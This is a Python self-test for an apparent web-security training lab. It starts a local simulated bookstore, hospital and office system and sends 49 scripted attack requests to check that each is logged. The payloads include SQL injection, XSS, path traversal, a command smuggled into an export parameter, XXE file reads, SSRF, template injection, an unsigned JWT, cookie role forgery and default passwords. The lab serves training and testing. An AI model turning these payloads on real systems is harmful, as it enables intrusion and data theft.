"""实训区自测：对 49 处逐一执行预期动作，断言被记录。"""

from __future__ import annotations

import base64
import http.cookiejar
import sys
import threading
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from http.server import ThreadingHTTPServer

from lab import core, sim
from lab.ranges import SITES, found_set

PORT = 8127
BASE = f"http://127.0.0.1:{PORT}"

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def _sid():
    for c in jar:
        if c.name == "sid":
            return c.value
    return ""


def call(method, path, data=None, headers=None, extra_cookie=""):
    hdrs = dict(headers or {})
    if extra_cookie:
        hdrs["Cookie"] = f"sid={_sid()}; {extra_cookie}"
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    if body:
        hdrs["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(BASE + path, data=body, headers=hdrs, method=method)
    with opener.open(req, timeout=15) as r:
        return r.read().decode("utf-8", "replace")


def get(path, **kw):
    return call("GET", path, **kw)


def post(path, data, **kw):
    return call("POST", path, data, **kw)


def burst(path, data, n=10):
    body = urllib.parse.urlencode(data).encode()

    def one(_):
        req = urllib.request.Request(
            BASE + path,
            data=body,
            headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": f"sid={_sid()}"},
            method="POST",
        )
        with opener.open(req, timeout=20) as r:
            r.read()

    with ThreadPoolExecutor(max_workers=n) as ex:
        list(ex.map(one, range(n)))


def b64(s):
    return base64.b64encode(s.encode()).decode()


STEPS = [
    # ---------------- 书店 19
    ("shop-01", lambda: get("/r/shop/admin")),
    ("shop-02", lambda: get("/r/shop/admin/orders.csv")),
    ("shop-03", lambda: (post("/r/shop/login", {"u": "lin.xiaoyu", "p": "Sunny@2026", "next": "/r/shop/me"}),
                         get("/r/shop/order/5002"))),
    ("shop-04", lambda: post("/r/shop/admin/goods/price", {"id": "1001", "price": "1"})),
    ("shop-05", lambda: post("/r/shop/checkout", {"book": "1001", "price": "0.01", "qty": "1"})),
    ("shop-06", lambda: post("/r/shop/checkout", {"book": "1001", "price": "84", "qty": "-1"})),
    ("shop-07", lambda: burst("/r/shop/checkout", {"book": "1001", "price": "84", "qty": "1", "coupon": "SALE10"})),
    ("shop-08", lambda: get("/r/shop/backup/shop.zip")),
    ("shop-09", lambda: (post("/r/shop/me/avatar", {"name": "a.png", "note": "x"}), get("/r/shop/uploads/"))),
    ("shop-10", lambda: get("/r/shop/books?q=%27")),
    ("shop-11", lambda: post("/r/shop/reviews", {"name": "x", "content": "<script>alert(1)</script>"})),
    ("shop-12", lambda: get("/r/shop/search?q=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E")),
    ("shop-13", lambda: get("/r/shop/help?page=../../../flag-shop.txt")),
    ("shop-14", lambda: get("/r/shop/admin/export?fmt=pdf%3Bcat+%2Fflag-shop.txt")),
    ("shop-15", lambda: post("/r/shop/me/avatar", {"name": "a.phtml", "note": "x"})),
    ("shop-16", lambda: get("/r/shop/login?next=https://evil.example/x")),
    ("shop-17", lambda: post("/r/shop/login", {"u": "admin", "p": "admin123", "next": "/r/shop/me"})),
    ("shop-18", lambda: get("/r/shop/me", extra_cookie="shop_role=admin")),
    ("shop-19", lambda: get("/r/shop/book/1001?debug=1")),
    # ---------------- 医院 15
    ("hos-01", lambda: get("/r/hospital/doctor")),
    ("hos-02", lambda: (post("/r/hospital/login", {"u": "zhangwei", "p": "123456", "next": "/r/hospital/records"}),
                        get("/r/hospital/report/R-1002"))),
    ("hos-03", lambda: get("/r/hospital/appointment/A-3002")),
    ("hos-04", lambda: get("/r/hospital/admin")),
    ("hos-05", lambda: get("/r/hospital/admin/patients")),
    ("hos-06", lambda: get("/r/hospital/list?q=%27")),
    ("hos-07", lambda: post("/r/hospital/login", {"u": "' OR 1=1 -- ", "p": "x", "next": "/r/hospital/records"})),
    ("hos-08", lambda: post("/r/hospital/login", {"u": "doctor01", "p": "123456", "next": "/r/hospital/records"})),
    ("hos-09", lambda: get("/r/hospital/me", extra_cookie="hos_role=admin")),
    ("hos-10", lambda: get("/r/hospital/share?token=" + sim.jwt_encode({"rid": "R-1002"}, "", alg="none"))),
    ("hos-11", lambda: get("/r/hospital/sms?phone=13800000000")),
    ("hos-12", lambda: post("/r/hospital/register", {"name": "测试", "dept": "内科", "fee": "-20"})),
    ("hos-13", lambda: get("/r/hospital/download?file=../../../flag-hospital.txt")),
    ("hos-14", lambda: get("/r/hospital/login?next=https://evil.example/x")),
    ("hos-15", lambda: get("/r/hospital/report/R-9999")),
    # ---------------- OA 15
    ("oa-01", lambda: get("/r/office/admin")),
    ("oa-02", lambda: (post("/r/office/login", {"u": "emp001", "p": "chenmo2026"}),
                       get("/r/office/employee/emp002"))),
    ("oa-03", lambda: get("/r/office/expense/E-2002")),
    ("oa-04", lambda: post("/r/office/expense/approve", {"id": "E-2001"})),
    ("oa-05", lambda: post("/r/office/notice", {"title": "x", "content": "<script>alert(1)</script>"})),
    ("oa-06", lambda: post("/r/office/me/avatar", {"name": "a.phtml"})),
    ("oa-07", lambda: get("/r/office/admin/export?fmt=pdf%3Bcat+%2Fflag-oa.txt")),
    ("oa-08", lambda: get("/r/office/me/avatar-fetch?url=http://intranet.local/x.png")),
    ("oa-09", lambda: get("/r/office/expense/import?xml=%3C%3Fxml+version%3D%221.0%22%3F%3E%3C!DOCTYPE+r+%5B%3C!ENTITY+x+SYSTEM+%22file%3A%2F%2F%2Fflag-oa.txt%22%3E%5D%3E%3Cr%3E%26x%3B%3C%2Fr%3E")),
    ("oa-10", lambda: get("/r/office/notice/template?text=%7B%7Bapp.flag%7D%7D")),
    ("oa-11", lambda: get("/r/office/me", extra_cookie="oa_prefs=" + b64("OBJ|Prefs|theme=dark;role=admin"))),
    ("oa-12", lambda: get("/r/office/backup.zip")),
    ("oa-13", lambda: get("/r/office/files/")),
    ("oa-14", lambda: post("/r/office/login", {"u": "admin", "p": "admin"})),
    ("oa-15", lambda: burst("/r/office/expense/submit", {"item": "打车", "amount": "88"})),
]


def main():
    server = ThreadingHTTPServer(("127.0.0.1", PORT), core.App)
    threading.Thread(target=server.serve_forever, daemon=True).start()

    print("站点：", {s.id: len(s.findings) for s in SITES.values()})
    fails = []
    for fid, step in STEPS:
        try:
            step()
        except Exception as e:
            fails.append((fid, f"异常 {e}"))
            print(f"  [ERR ] {fid}: {e}")
            continue
        ok = fid in found_set()
        print(("  [ OK ] " if ok else "  [FAIL] ") + fid)
        if not ok:
            fails.append((fid, "未记录"))

    all_ids = {f.id for s in SITES.values() for f in s.findings}
    covered = {fid for fid, _ in STEPS}
    missing = sorted(all_ids - covered)
    if missing:
        print("未覆盖：", missing)
        fails.append(("coverage", str(missing)))
    extra = sorted(covered - all_ids)
    if extra:
        print("多余：", extra)

    print("-" * 46)
    if fails:
        print(f"失败 {len(fails)}：")
        for f, w in fails:
            print(f"  - {f}: {w}")
        server.shutdown()
        sys.exit(1)
    print(f"全部通过：{len(STEPS)} 处 / 总计 {len(all_ids)} 处")


if __name__ == "__main__":
    main()
